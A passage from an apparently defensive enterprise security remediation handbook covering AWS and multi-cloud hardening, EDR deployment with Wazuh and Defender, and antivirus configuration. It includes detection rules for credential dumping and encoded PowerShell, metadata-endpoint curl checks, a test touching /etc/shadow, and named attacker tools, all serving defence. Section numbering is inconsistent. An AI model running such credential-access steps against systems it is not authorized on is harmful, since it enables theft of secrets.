1. Deauthentication floods (tool: `mdk4`, `aireplay-ng`)
2. SSID spoofing / evil twin (same SSID, different BSSID or channel)
3. Rogue APs (any BSSID not in approved inventory)
4. WPS probing (WPS-enabled probes from scanning tools)
5. Probe request harvesting (passive capture of client preferred networks)

### Verification

```bash
# Verify 802.1X is required (WPA2-Enterprise)
# Try to connect to SSID with just a password (no certificate) — should fail
nmcli dev wifi connect "CorpNetwork" password "anything"
# Expected: Connection failed — 802.1X auth required

# Test FreeRADIUS authentication
radtest validuser validpass 127.0.0.1 0 testing123
# Expected: Access-Accept
radtest validuser wrongpass 127.0.0.1 0 testing123
# Expected: Access-Reject

# Verify WPS is disabled
wash -i wlan0 -C 2>/dev/null
# Should return no results for your SSID

# Verify guest network isolation
# Connect a device to guest SSID, try to ping internal servers
ping 10.0.20.1    # Server VLAN gateway — should timeout
ping 10.0.30.1    # Workstation VLAN gateway — should timeout
curl http://10.0.20.50:8080   # Should fail

# Confirm Kismet is detecting known APs
grep "CorpNetwork" /var/log/kismet/*.kismet.log | head -5
# Should show authorized BSSIDs — confirm matches your AP inventory

# Verify EAP-TLS cipher strength
# Connect a client and capture the TLS handshake with Wireshark
# Filter: tls.handshake.type == 1 (Client Hello)
# Check cipher suites offered — should not include RC4, DES, MD5
```

### Tools
FreeRADIUS, `hostapd`, `aircrack-ng` suite (`airodump-ng`, `airmon-ng`, `aireplay-ng`), Kismet (WIDS), `wash` (WPS detection), `radtest` (RADIUS testing), `nmcli`, OpenWrt (for AP configuration), Cisco Meraki / Aruba / Ubiquiti (enterprise AP management)

---

*End of Addendum — Sections 64–70*

*Combine with the main remediation handbook. Sections 64–70 map to defensive infrastructure. Per-vulnerability fixes in sections 1–63 are the application/service layer. This layer is the network substrate both sit on.*

---
# Remediation Handbook — Enterprise Addendum
## Sections 71–78: Cloud, Endpoint, Patch, Backup, Email, MDM

**Edition:** v1.1 Addendum
**Status:** Complete
**Companion to:** remediation_handbook.md

---

> **LEGAL NOTICE**
> All commands, configurations, and procedures documented here are defensive measures for authorized security practitioners. Use only on systems you own or have explicit written permission to modify.

---

## TABLE OF CONTENTS

- [70. Cloud Security (AWS)](#70-cloud-security-aws)
- [71. Cloud Security (General / Multi-Cloud)](#71-cloud-security-general--multi-cloud)
- [72. Endpoint Detection and Response (EDR)](#72-endpoint-detection-and-response-edr)
- [73. Antivirus and Anti-Malware (Endpoint)](#73-antivirus-and-anti-malware-endpoint)
- [74. Patch Management Program](#74-patch-management-program)
- [75. Backup and Ransomware-Resilient Recovery](#75-backup-and-ransomware-resilient-recovery)
- [76. Email Security Gateway](#76-email-security-gateway)
- [77. Mobile Device Management (MDM)](#77-mobile-device-management-mdm)

---

## 71. Cloud Security (AWS)

### What it is

AWS cloud misconfiguration is the leading cause of enterprise data breaches. The attack surface is large: S3 buckets exposed to the public internet, IAM roles with wildcard permissions, security groups that open SSH to 0.0.0.0/0, root accounts without MFA, and no audit trail via CloudTrail. Unlike on-premise infrastructure, cloud misconfigurations are often discoverable by unauthenticated internet scanners within minutes of creation. The AWS Shared Responsibility Model means AWS secures the cloud infrastructure itself — you are responsible for everything you configure inside it.

### Impact

A public S3 bucket can expose gigabytes of customer PII, credentials, or source code with zero attacker effort. An overly permissive IAM role can allow privilege escalation to full account compromise. An unrestricted security group is an open invitation for brute-force, exploitation, or ransomware deployment directly to EC2 instances. Absence of CloudTrail means an attacker can operate in your account for months without leaving an audit trail you can recover from.

### Detection

**S3 Bucket Audit — Public Access Check:**
```bash
# List all buckets
aws s3api list-buckets --query "Buckets[].Name" --output text

# Check Block Public Access settings on each bucket
aws s3api get-public-access-block --bucket BUCKET_NAME

# Check bucket ACL for public grants
aws s3api get-bucket-acl --bucket BUCKET_NAME

# Check bucket policy for public access
aws s3api get-bucket-policy --bucket BUCKET_NAME | python3 -m json.tool

# One-liner to check all buckets for public access block status
for bucket in $(aws s3api list-buckets --query "Buckets[].Name" --output text); do
  echo "=== $bucket ==="; aws s3api get-public-access-block --bucket $bucket 2>&1; done
```

**IAM Audit — Overly Permissive Policies:**
```bash
# Get account summary (root MFA, active keys, policy counts)
aws iam get-account-summary

# List IAM users
aws iam list-users --query "Users[*].[UserName,CreateDate,PasswordLastUsed]" --output table

# Check for access keys per user and their last use
aws iam list-users --query "Users[].UserName" --output text | \
  xargs -I{} bash -c 'echo "User: {}"; aws iam list-access-keys --user-name {} \
  --query "AccessKeyMetadata[*].[AccessKeyId,Status,CreateDate]" --output table'

# Find unused access keys (no use in 90+ days)
aws iam generate-credential-report
aws iam get-credential-report --query Content --output text | base64 -d | \
  awk -F, '$10 != "N/A" {print $1, $10}'

# Find policies with * actions (dangerous wildcards)
aws iam list-policies --scope Local --query "Policies[].Arn" --output text | \
  xargs -I{} aws iam get-policy-version \
  --policy-arn {} \
  --version-id $(aws iam get-policy --policy-arn {} --query "Policy.DefaultVersionId" --output text) \
  --query "PolicyVersion.Document"

# Access Advisor — what services a user actually uses
aws iam generate-service-last-accessed-details --arn arn:aws:iam::ACCOUNT_ID:user/USERNAME
# Then poll:
aws iam get-service-last-accessed-details --job-id JOB_ID
```

**Security Groups — Open SSH/RDP:**
```bash
# Find security groups with 0.0.0.0/0 on port 22 (SSH)
aws ec2 describe-security-groups \
  --filters "Name=ip-permission.from-port,Values=22" \
             "Name=ip-permission.to-port,Values=22" \
             "Name=ip-permission.cidr,Values=0.0.0.0/0" \
  --query "SecurityGroups[*].[GroupId,GroupName,Description]" --output table

# Find security groups with 0.0.0.0/0 on port 3389 (RDP)
aws ec2 describe-security-groups \
  --filters "Name=ip-permission.from-port,Values=3389" \
             "Name=ip-permission.to-port,Values=3389" \
             "Name=ip-permission.cidr,Values=0.0.0.0/0" \
  --query "SecurityGroups[*].[GroupId,GroupName,Description]" --output table

# Find all SGs with ANY port open to 0.0.0.0/0
aws ec2 describe-security-groups \
  --filters "Name=ip-permission.cidr,Values=0.0.0.0/0" \
  --query "SecurityGroups[*].{ID:GroupId,Name:GroupName,Rules:IpPermissions}" \
  --output json
```

**CloudTrail Status:**
```bash
aws cloudtrail describe-trails
aws cloudtrail get-trail-status --name TRAIL_NAME
```

**GuardDuty Status:**
```bash
aws guardduty list-detectors
aws guardduty get-detector --detector-id DETECTOR_ID
```

### Remediation

**Block all public S3 access at account level:**
```bash
# Apply to entire AWS account (blocks all current and future public buckets)
aws s3control put-public-access-block \
  --account-id ACCOUNT_ID \
  --public-access-block-configuration \
    BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true

# Apply to individual bucket
aws s3api put-public-access-block --bucket BUCKET_NAME \
  --public-access-block-configuration \
    BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true
```

**Enforce MFA on root and all IAM users:**
```bash
# Create MFA device (virtual)
aws iam create-virtual-mfa-device --virtual-mfa-device-name MyMFADevice \
  --outfile /tmp/qrcode.png --bootstrap-method QRCodePNG

# Enable MFA for root — do via console (cannot be done via CLI for root)
# For IAM users:
aws iam enable-mfa-device \
  --user-name USERNAME \
  --serial-number arn:aws:iam::ACCOUNT_ID:mfa/USERNAME \
  --authentication-code1 CODE1 \
  --authentication-code2 CODE2

# Attach IAM policy that denies all actions unless MFA is present
cat > /tmp/require-mfa.json << 'EOF'
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "DenyWithoutMFA",
      "Effect": "Deny",
      "NotAction": ["iam:CreateVirtualMFADevice","iam:EnableMFADevice","iam:ListMFADevices","sts:GetSessionToken"],
      "Resource": "*",
      "Condition": {"BoolIfExists": {"aws:MultiFactorAuthPresent": "false"}}
    }
  ]
}
EOF
aws iam put-user-policy --user-name USERNAME --policy-name RequireMFA \
  --policy-document file:///tmp/require-mfa.json
```

**Revoke unused access keys:**
```bash
# Deactivate key (reversible — do this first, verify, then delete)
aws iam update-access-key --user-name USERNAME --access-key-id AKID --status Inactive

# After confirming nothing broke (72h wait), delete permanently
aws iam delete-access-key --user-name USERNAME --access-key-id AKID
```

**Restrict security groups:**
```bash
# Remove 0.0.0.0/0 SSH access from security group
aws ec2 revoke-security-group-ingress \
  --group-id sg-XXXXXXXX \
  --protocol tcp \
  --port 22 \
  --cidr 0.0.0.0/0

# Replace with specific CIDR (your office/VPN IP range)
aws ec2 authorize-security-group-ingress \
  --group-id sg-XXXXXXXX \
  --protocol tcp \
  --port 22 \
  --cidr 203.0.113.0/24
```

**Enable CloudTrail (multi-region, all events):**
```bash
# Create S3 bucket for CloudTrail logs
aws s3api create-bucket --bucket my-cloudtrail-logs-$(date +%s) --region us-east-1

# Enable CloudTrail
aws cloudtrail create-trail \
  --name my-management-trail \
  --s3-bucket-name my-cloudtrail-logs-TIMESTAMP \
  --is-multi-region-trail \
  --enable-log-file-validation

aws cloudtrail start-logging --name my-management-trail

# Enable data events (S3 reads/writes, Lambda invocations)
aws cloudtrail put-event-selectors \
  --trail-name my-management-trail \
  --event-selectors '[{"ReadWriteType":"All","IncludeManagementEvents":true,"DataResources":[{"Type":"AWS::S3::Object","Values":["arn:aws:s3:::"]}]}]'
```

**Enable GuardDuty:**
```bash
aws guardduty create-detector --enable --finding-publishing-frequency FIFTEEN_MINUTES
```

**Enable AWS Config with managed rules:**
```bash
# Create Config recorder
aws configservice put-configuration-recorder \
  --configuration-recorder name=default,roleARN=arn:aws:iam::ACCOUNT_ID:role/ConfigRole \
  --recording-group allSupported=true,includeGlobalResourceTypes=true

# Create delivery channel
aws configservice put-delivery-channel \
  --delivery-channel name=default,s3BucketName=my-config-bucket

aws configservice start-configuration-recorder --configuration-recorder-name default

# Deploy managed rules
aws configservice put-config-rule --config-rule '{
  "ConfigRuleName": "s3-bucket-public-read-prohibited",
  "Source": {"Owner": "AWS", "SourceIdentifier": "S3_BUCKET_PUBLIC_READ_PROHIBITED"}
}'

aws configservice put-config-rule --config-rule '{
  "ConfigRuleName": "root-account-mfa-enabled",
  "Source": {"Owner": "AWS", "SourceIdentifier": "ROOT_ACCOUNT_MFA_ENABLED"}
}'

aws configservice put-config-rule --config-rule '{
  "ConfigRuleName": "iam-user-no-policies-check",
  "Source": {"Owner": "AWS", "SourceIdentifier": "IAM_USER_NO_POLICIES_CHECK"}
}'
```

### Verification

```bash
# Confirm S3 public access blocked
aws s3api get-public-access-block --bucket BUCKET_NAME
# Expected: all four values = true

# Confirm CloudTrail logging
aws cloudtrail get-trail-status --name my-management-trail
# Expected: IsLogging: true

# Confirm GuardDuty active
aws guardduty list-detectors
aws guardduty get-detector --detector-id DETECTOR_ID | grep Status
# Expected: "Status": "ENABLED"

# Run Scout Suite for comprehensive audit
pip install scoutsuite
scout aws --report-dir ./scout-report

# Run Prowler (CIS AWS benchmarks)
pip install prowler
prowler aws --checks s3_bucket_public_access s3_bucket_public_acls_prohibited \
  iam_root_mfa_enabled cloudtrail_multi_region_enabled
```

### Tools

- **AWS CLI** — `pip install awscli` — primary audit and remediation interface
- **Scout Suite** — `pip install scoutsuite` — comprehensive cloud security posture audit
- **Prowler** — `pip install prowler` — CIS AWS Benchmark compliance checks
- **Pacu** — AWS exploitation framework (for authorized red team testing of your own account)
- **AWS Security Hub** — native AWS service, aggregates GuardDuty/Config/Inspector findings
- **AWS Trusted Advisor** — built-in, free tier covers security checks

---

## 72. Cloud Security (General / Multi-Cloud)

### What it is

Cloud Security Posture Management (CSPM) is the discipline of continuously auditing cloud infrastructure configuration across one or more cloud providers against known-good baselines such as the CIS Cloud Benchmarks. Multi-cloud environments introduce compounding risk: a misconfiguration pattern learned in AWS may not apply to GCP or Azure, service account key sprawl is invisible across providers, and identity federation between clouds creates privilege escalation paths that single-cloud tools miss entirely. CSPM tools automate the gap between what your cloud configuration is and what it should be, in real time.

### Impact

Service account keys with broad permissions and no expiry are the cloud equivalent of a skeleton key. A compromised GCP service account key can exfiltrate BigQuery datasets, spin up compute for cryptomining, or exfiltrate secrets from Secret Manager. Instance metadata services (IMDS) on AWS EC2 and GCP instances expose temporary credentials — SSRF vulnerabilities in web applications can reach the metadata endpoint and extract credentials for the underlying cloud identity without any direct cloud access. Storage ACL misconfigurations (public GCS buckets, public Azure Blob containers) follow the same pattern as AWS S3 but are frequently overlooked in cross-cloud audits.

### Detection

**AWS — Enforce IMDSv2 (blocks credential theft via SSRF):**
```bash
# Check IMDSv2 enforcement status on all EC2 instances
aws ec2 describe-instances \
  --query "Reservations[*].Instances[*].{ID:InstanceId,IMDS:MetadataOptions}" \
  --output table

# Specifically flag instances where HttpTokens != required
aws ec2 describe-instances \
  --query "Reservations[*].Instances[*].{ID:InstanceId,HttpTokens:MetadataOptions.HttpTokens}" \
  --output table | grep -v required
```

**GCP — Audit service account keys:**
```bash
# Install gcloud CLI: https://cloud.google.com/sdk/docs/install
gcloud auth login
gcloud config set project PROJECT_ID

# List all service accounts
gcloud iam service-accounts list

# List keys per service account (user-managed keys are the risk)
gcloud iam service-accounts keys list \
  --iam-account=SA_EMAIL \
  --filter="keyType=USER_MANAGED"

# Check metadata server access restrictions
gcloud compute instances describe INSTANCE_NAME \
  --format="get(metadata.items)"
```

**Azure — Audit storage and IAM:**
```bash
# Install Azure CLI: https://docs.microsoft.com/en-us/cli/azure/install-azure-cli
az login

# Check for publicly accessible blob containers
az storage account list --query "[].name" -o tsv | \
  xargs -I{} az storage container list --account-name {} --query "[?properties.publicAccess!='None'].name"

# List all role assignments (find overly broad assignments)
az role assignment list --all \
  --query "[?roleDefinitionName=='Owner' || roleDefinitionName=='Contributor']" \
  --output table
```

**CSPM Tools — Multi-Cloud Scan:**
```bash
# Prowler (supports AWS, GCP, Azure, Microsoft365)
pip install prowler
prowler aws    # AWS audit
prowler gcp    # GCP audit
prowler azure  # Azure audit

# Trivy — cloud config scanning (IaC and live cloud)
# Install: https://aquasecurity.github.io/trivy/
trivy aws --service s3,iam,ec2,cloudtrail --region us-east-1

# Checkov — IaC scanning (Terraform, CloudFormation, Kubernetes)
pip install checkov
checkov -d ./terraform/ --framework terraform
checkov -d ./cloudformation/ --framework cloudformation
```

### Remediation

**Enforce IMDSv2 on all existing EC2 instances:**
```bash
# Enforce IMDSv2 on a specific instance
aws ec2 modify-instance-metadata-options \
  --instance-id i-XXXXXXXXXX \
  --http-tokens required \
  --http-endpoint enabled

# Enforce on ALL instances in region
aws ec2 describe-instances \
  --query "Reservations[*].Instances[*].InstanceId" \
  --output text | \
  xargs -I{} aws ec2 modify-instance-metadata-options \
    --instance-id {} \
    --http-tokens required \
    --http-endpoint enabled

# Set account-level default to require IMDSv2 for NEW instances
aws ec2 modify-instance-metadata-defaults \
  --http-tokens required \
  --http-endpoint enabled
```

**Rotate and limit GCP service account keys:**
```bash
# Delete old user-managed keys
gcloud iam service-accounts keys delete KEY_ID \
  --iam-account=SA_EMAIL

# Create new key with immediate rotation
gcloud iam service-accounts keys create /tmp/new-sa-key.json \
  --iam-account=SA_EMAIL

# Restrict service account to minimum required roles
# First: remove broad roles
gcloud projects remove-iam-policy-binding PROJECT_ID \
  --member=serviceAccount:SA_EMAIL \
  --role=roles/editor

# Add only what's needed (example: read-only BigQuery)
gcloud projects add-iam-policy-binding PROJECT_ID \
  --member=serviceAccount:SA_EMAIL \
  --role=roles/bigquery.dataViewer
```

**Apply CIS Cloud Benchmark controls (Terraform example for AWS):**
```hcl
# CIS 1.14 — Ensure hardware MFA for root
# CIS 2.1 — Ensure CloudTrail enabled in all regions
# CIS 2.6 — Ensure S3 bucket access logging enabled on CloudTrail bucket

resource "aws_s3_bucket_public_access_block" "cloudtrail" {
  bucket = aws_s3_bucket.cloudtrail.id
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}

resource "aws_cloudtrail" "main" {
  name                          = "org-cloudtrail"
  s3_bucket_name                = aws_s3_bucket.cloudtrail.id
  is_multi_region_trail         = true
  enable_log_file_validation    = true
  include_global_service_events = true
}

# CIS 4.1 — Ensure no security groups allow 0.0.0.0/0 on SSH
resource "aws_security_group_rule" "deny_ssh_public" {
  # Do NOT add 0.0.0.0/0 — use specific CIDRs only
  type        = "ingress"
  from_port   = 22
  to_port     = 22
  protocol    = "tcp"
  cidr_blocks = ["10.0.0.0/8"]  # Internal only
  security_group_id = aws_security_group.example.id
}
```

**Enforce least-privilege IAM — AWS permission boundary:**
```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": ["s3:GetObject","s3:PutObject","s3:ListBucket"],
      "Resource": ["arn:aws:s3:::my-specific-bucket","arn:aws:s3:::my-specific-bucket/*"]
    },
    {
      "Effect": "Deny",
      "Action": ["iam:*","organizations:*","account:*"],
      "Resource": "*"
    }
  ]
}
```

### Verification

```bash
# Verify IMDSv2 is enforced (attempt IMDSv1 call from instance — should fail)
# From inside EC2 instance:
curl -s http://169.254.169.254/latest/meta-data/instance-id
# Should return: 401 Unauthorized (IMDSv1 blocked)

# IMDSv2 call (should succeed)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/instance-id

# Run Prowler baseline and track score over time
prowler aws --output-formats json --output-filename ./prowler-baseline-$(date +%Y%m%d)

# CIS Benchmark compliance report
prowler aws --compliance cis_1.5_aws -M html
```

### Tools

- **Prowler** — `pip install prowler` — AWS/GCP/Azure CIS benchmark audits
- **Checkov** — `pip install checkov` — IaC misconfiguration scanning
- **Trivy** — cloud config and container scanning, `brew install trivy` / Linux packages
- **ScoutSuite** — `pip install scoutsuite` — multi-cloud security audit
- **CloudMapper** — AWS network visualization and exposure analysis
- **Steampipe** — SQL queries against live cloud APIs (`select * from aws_s3_bucket where bucket_policy_is_public`)
- **Wiz / Orca / Lacework** — commercial CSPM, agent-less, graph-based

---

## 73. Endpoint Detection and Response (EDR)

### What it is

Endpoint Detection and Response (EDR) is a category of security tooling that continuously records endpoint activity — process creation, file writes, network connections, registry changes, memory access — and applies detection logic to identify attacker behavior patterns. Unlike traditional antivirus (signature matching against known malware), EDR detects behavioral indicators: a process injecting code into another process, a script interpreter spawning a reverse shell, or a normal binary being used to dump credentials from LSASS. EDR generates telemetry that feeds both real-time alerting and forensic investigation. Without EDR, post-incident investigation is guesswork.

### Impact

Without EDR, attackers operating via living-off-the-land techniques (PowerShell, WMI, certutil, mshta, regsvr32) are invisible — these tools are legitimate Windows binaries that AV does not flag. Credential dumping (Mimikatz, LSASS dump), lateral movement (PsExec, WMI remote execution), and persistence mechanisms (scheduled tasks, registry run keys, service installation) go undetected. Mean time to detect (MTTD) without EDR is typically 200+ days; with tuned EDR, hours to days.

### Detection — Assess current EDR state

**Windows — Check Defender for Endpoint (MDE) enrollment:**
```powershell
# Check if MDE sensor is running
Get-Service -Name "Sense" | Select-Object Name, Status, StartType

# Check sensor health (requires MDE onboarding)
sc query sense

# Check Windows Defender ATP service
Get-MpComputerStatus | Select-Object AMRunningMode, RealTimeProtectionEnabled, BehaviorMonitorEnabled
```

**Linux — Check if Wazuh agent is installed and reporting:**
```bash
# Check agent status
systemctl status wazuh-agent

# Check if agent is connected to manager
/var/ossec/bin/agent_control -l

# Check last event time
tail -100 /var/ossec/logs/ossec.log | grep -E "Connected|Disconnected|ERROR"
```

### Remediation

**Option A: Wazuh (Open Source — Linux, Windows, macOS)**

Install Wazuh Manager (server):
```bash
# Ubuntu/Debian — Add Wazuh repo
curl -s https://packages.wazuh.com/key/GPG-KEY-WAZUH | gpg --no-default-keyring \
  --keyring gnupg-ring:/usr/share/keyrings/wazuh.gpg --import
chmod 644 /usr/share/keyrings/wazuh.gpg

echo "deb [signed-by=/usr/share/keyrings/wazuh.gpg] https://packages.wazuh.com/4.x/apt/ stable main" \
  | tee -a /etc/apt/sources.list.d/wazuh.list

apt-get update && apt-get install -y wazuh-manager wazuh-api

# Start services
systemctl daemon-reload
systemctl enable wazuh-manager wazuh-api
systemctl start wazuh-manager wazuh-api
```

Install Wazuh Agent (on endpoints — Linux):
```bash
apt-get update && apt-get install -y wazuh-agent

# Configure manager address
sed -i 's/MANAGER_IP/YOUR_MANAGER_IP/' /var/ossec/etc/ossec.conf

systemctl daemon-reload
systemctl enable wazuh-agent
systemctl start wazuh-agent

# Verify connection
/var/ossec/bin/agent_control -l
```

Install Wazuh Agent (Windows — PowerShell):
```powershell
# Download and install agent
$url = "https://packages.wazuh.com/4.x/windows/wazuh-agent-4.7.0-1.msi"
Invoke-WebRequest -Uri $url -OutFile "$env:TEMP\wazuh-agent.msi"

msiexec /i "$env:TEMP\wazuh-agent.msi" /q `
  WAZUH_MANAGER="YOUR_MANAGER_IP" `
  WAZUH_REGISTRATION_SERVER="YOUR_MANAGER_IP"

# Start service
Start-Service -Name WazuhSvc
Set-Service -Name WazuhSvc -StartupType Automatic

# Verify
Get-Service WazuhSvc
```

**Tune Wazuh rules for high-priority detections:**
```xml
<!-- Add to /var/ossec/etc/rules/local_rules.xml -->
<group name="windows,credential_access">
  <!-- Detect LSASS memory access (credential dumping) -->
  <rule id="100001" level="15">
    <if_group>sysmon</if_group>
    <field name="win.eventdata.targetImage" type="pcre2">(?i)lsass\.exe</field>
    <description>Possible credential dumping: process accessed LSASS</description>
    <mitre>
      <id>T1003.001</id>
    </mitre>
  </rule>

  <!-- Detect PowerShell encoded commands -->
  <rule id="100002" level="12">
    <if_group>windows</if_group>
    <field name="win.eventdata.commandLine" type="pcre2">(?i)-enc|-encodedcommand</field>
    <description>PowerShell encoded command execution detected</description>
    <mitre>
      <id>T1059.001</id>
    </mitre>
  </rule>
</group>
```

**Option B: Microsoft Defender for Endpoint (Windows — Enterprise)**

Enable via PowerShell (requires M365 E5 or MDE P2 license):
```powershell
# Enable Defender ATP behavioral monitoring
Set-MpPreference -BehaviorMonitorEnabled $true
Set-MpPreference -DisableRealtimeMonitoring $false

# Enable attack surface reduction rules
# Block credential stealing from LSASS
Add-MpPreference -AttackSurfaceReductionRules_Ids 9e6c4e1f-7d60-472f-ba1a-a39ef669e4b3 `
  -AttackSurfaceReductionRules_Actions Enabled

# Block process creations from PSExec and WMI commands
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c `
  -AttackSurfaceReductionRules_Actions Enabled

# Block Office applications from creating child processes
Add-MpPreference -AttackSurfaceReductionRules_Ids d4f940ab-401b-4efc-aadc-ad5f3c50688a `
  -AttackSurfaceReductionRules_Actions Enabled

# Onboard to MDE (requires tenant-specific onboarding script from portal.microsoft.com)
# Download from: Security Center > Settings > Endpoints > Device Management > Onboarding
# Run the downloaded WindowsDefenderATPOnboardingScript.cmd as administrator
```

**Alert triage workflow:**

Priority 1 — Immediate response (auto-escalate):
- LSASS access / credential dumping
- Lateral movement (PsExec, WMI remote execution)
- Ransomware file activity (mass file encryption pattern)
- C2 beaconing (periodic outbound to unusual IPs)

Priority 2 — Investigate within 4h:
- Encoded PowerShell commands
- Scheduled task creation by non-admin users
- Registry persistence key writes
- Unusual parent-child process relationships (Word → cmd.exe)

Priority 3 — Review daily:
- Failed login thresholds
- USB device insertion (if policy enforced)
- Script execution from temp directories

### Verification

**Confirm Wazuh agent is active and sending events:**
```bash
# On manager:
/var/ossec/bin/agent_control -l
# Lists all agents with connection status, last keepalive

# Generate a test alert (simulate suspicious command)
# On an agent Linux host:
ls /etc/shadow  # This should trigger rule 2502 (access to sensitive file)

# On manager — check alert arrived
tail -f /var/ossec/logs/alerts/alerts.log | grep shadow

# Windows — test with EICAR file (safe test malware string)
# Download from eicar.org or create:
echo 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' \
  > C:\Users\Public\eicar_test.txt
# MDE/AV should quarantine within seconds
```

**Confirm MDE sensor is reporting to portal:**
```powershell
# Check sensor health locally
Get-Service -Name Sense
sc.exe query sense

# Run MDEClientAnalyzer (download from Microsoft):
# https://aka.ms/MDEClientAnalyzer
.\MDEClientAnalyzer.cmd
# Output: connectivity tests, sensor state, onboarding status
```

### Tools

- **Wazuh** — `https://wazuh.com/install/` — open source SIEM/EDR, agent-based
- **Microsoft Defender for Endpoint** — Windows built-in (P1/P2 license), integrates with Intune
- **Velociraptor** — open source endpoint visibility and live forensics (`github.com/Velocidex/velociraptor`)
- **OSSEC** — precursor to Wazuh, still viable for minimal deployments
- **Sysmon** — Microsoft Sysinternals, deep Windows process telemetry (feed into Wazuh/Splunk)
- **LimaCharlie** — cloud-native EDR, pay-per-sensor pricing model (good for SMB)
- **Elastic Security** — EDR + SIEM stack, free tier available

---

## 74. Antivirus and Anti-Malware (Endpoint)

### What it is

Antivirus and anti-malware software provides signature-based and heuristic detection of known malicious software. While AV alone is insufficient against modern threats (it is defeated by custom tooling, obfuscation, and living-off-the-land techniques), it remains an essential baseline control that catches commodity malware, script kiddies, accidental infections, and opportunistic ransomware that does not bother with evasion. For Linux servers, ClamAV is the primary open-source option. For Windows endpoints, Microsoft Defender has matured significantly and is competitive with paid alternatives when properly configured. The distinction between AV and EDR is that AV reacts to known-bad signatures; EDR detects behavioral patterns regardless of whether the binary is known.

### Impact

Without functional AV, commodity malware such as info-stealers (RedLine, Raccoon, Vidar), opportunistic ransomware (STOP/DJVU), and trojanized software installers execute freely. These account for the majority of SMB compromises — not sophisticated nation-state tools, but malware that any AV would catch. Misconfigurations such as disabled real-time scanning, stale signatures, and exclusions that cover entire directories (C:\, /var, /tmp) completely neutralize protection.

### Detection

**Linux — ClamAV status:**
```bash
# Check if installed
clamscan --version 2>/dev/null || echo "ClamAV not installed"
systemctl status clamav-daemon 2>/dev/null
systemctl status clamav-freshclam 2>/dev/null

# Check signature database age
sigtool --info /var/lib/clamav/main.cvd 2>/dev/null | grep "Build time"
# If older than 24h, signatures are stale
```

**Windows — Defender status:**
```powershell
# Full status dump
Get-MpComputerStatus | Select-Object AMProductVersion, AMServiceEnabled,
  AntispywareEnabled, AntivirusEnabled, BehaviorMonitorEnabled,
  IoavProtectionEnabled, NISEnabled, OnAccessProtectionEnabled,
  RealTimeProtectionEnabled, AntivirusSignatureAge, AntivirusSignatureLastUpdated

# Check for threats in quarantine
Get-MpThreat

# Check exclusions (look for dangerously broad ones)
Get-MpPreference | Select-Object ExclusionPath, ExclusionProcess, ExclusionExtension
```

### Remediation

**ClamAV — Linux installation and configuration:**
```bash
# Ubuntu/Debian
apt-get install -y clamav clamav-daemon

# RHEL/CentOS/Rocky
dnf install -y clamav clamd clamav-update

# Update signatures immediately
systemctl stop clamav-freshclam
freshclam
systemctl start clamav-freshclam

# Enable on-access scanning (clamonacc daemon — kernel-level, catches files as opened)
# Edit /etc/clamav/clamd.conf — enable these settings:
cat >> /etc/clamav/clamd.conf << 'EOF'
OnAccessIncludePath /home
OnAccessIncludePath /tmp
OnAccessIncludePath /var/www
OnAccessExcludeUname clamav
EOF

systemctl enable clamav-daemon
systemctl start clamav-daemon

# Configure freshclam for automatic signature updates
# /etc/clamav/freshclam.conf — ensure:
# Checks 24   (update 24 times per day)
# DatabaseMirror database.clamav.net

# Schedule regular scan via cron
cat > /etc/cron.daily/clamav-scan << 'EOF'
#!/bin/bash
LOGFILE="/var/log/clamav/daily-scan-$(date +%Y%m%d).log"
clamscan -r --infected --remove=no --log=$LOGFILE \
  /home /tmp /var/www /usr/local/bin 2>&1
# --remove=no: quarantine to separate location, never auto-delete
if grep -q "FOUND" $LOGFILE; then
  mail -s "ClamAV: Threats found on $(hostname)" admin@company.com < $LOGFILE
fi
EOF
chmod +x /etc/cron.daily/clamav-scan
```

**Manual scan with quarantine (not delete):**
```bash
# Create quarantine directory
mkdir -p /var/quarantine
chmod 700 /var/quarantine

# Scan and move infected files to quarantine (never --remove=yes in production)
clamscan -r --infected --move=/var/quarantine /path/to/scan 2>&1 | tee /var/log/clamav/manual-scan.log

# View quarantined files
ls -la /var/quarantine/
```

**Windows Defender — PowerShell configuration:**
```powershell
# Enable all protection components
Set-MpPreference -DisableRealtimeMonitoring $false
Set-MpPreference -DisableBehaviorMonitoring $false
Set-MpPreference -DisableIOAVProtection $false
Set-MpPreference -DisableScriptScanning $false
Set-MpPreference -DisableArchiveScanning $false

# Set signature update interval (every 1 hour)
Set-MpPreference -SignatureUpdateInterval 1

# Enable cloud protection (improves zero-day detection)
Set-MpPreference -MAPSReporting Advanced
Set-MpPreference -SubmitSamplesConsent SendSafeSamples

# Set quarantine behavior (never delete without review)
Set-MpPreference -QuarantinePurgeItemsAfterDelay 30  # Keep quarantine 30 days

# Remove dangerous broad exclusions (example: never exclude entire C:\)
Remove-MpPreference -ExclusionPath "C:\"

# Add legitimate narrow exclusions (example: only specific app directory)
Add-MpPreference -ExclusionPath "C:\Program Files\SpecificApp\data"

# Trigger immediate signature update
Update-MpSignature

# Run full scan (schedule during maintenance window)
Start-MpScan -ScanType FullScan
```

**Enterprise AV policy principles:**

1. Real-time scanning: always enabled on all file read/write operations — non-negotiable
2. Quarantine, never delete: quarantine allows recovery if AV false-positives on a legitimate file
3. Signatures: update interval 1–4 hours maximum; daily is insufficient
4. Central management: all endpoints report to central console — no unmanaged endpoints
5. Scan scheduling: full scans weekly during maintenance window; quick scans daily

**Exclusion hygiene — common bad exclusions to audit and remove:**

Bad exclusions that attackers abuse:
```powershell
# These are commonly added "for performance" but are dangerous:
# C:\Windows\Temp         -- malware frequently writes here
# C:\Users\*\AppData      -- browser exploits, dropper staging
# C:\                     -- entire system drive excluded (common mistake)
# *.ps1                   -- disables PowerShell script scanning
# *.vbs, *.js             -- disables script scanning
# /tmp                    -- Linux: primary malware staging directory
# /dev/shm                -- Linux: in-memory malware staging

# Audit current Windows exclusions
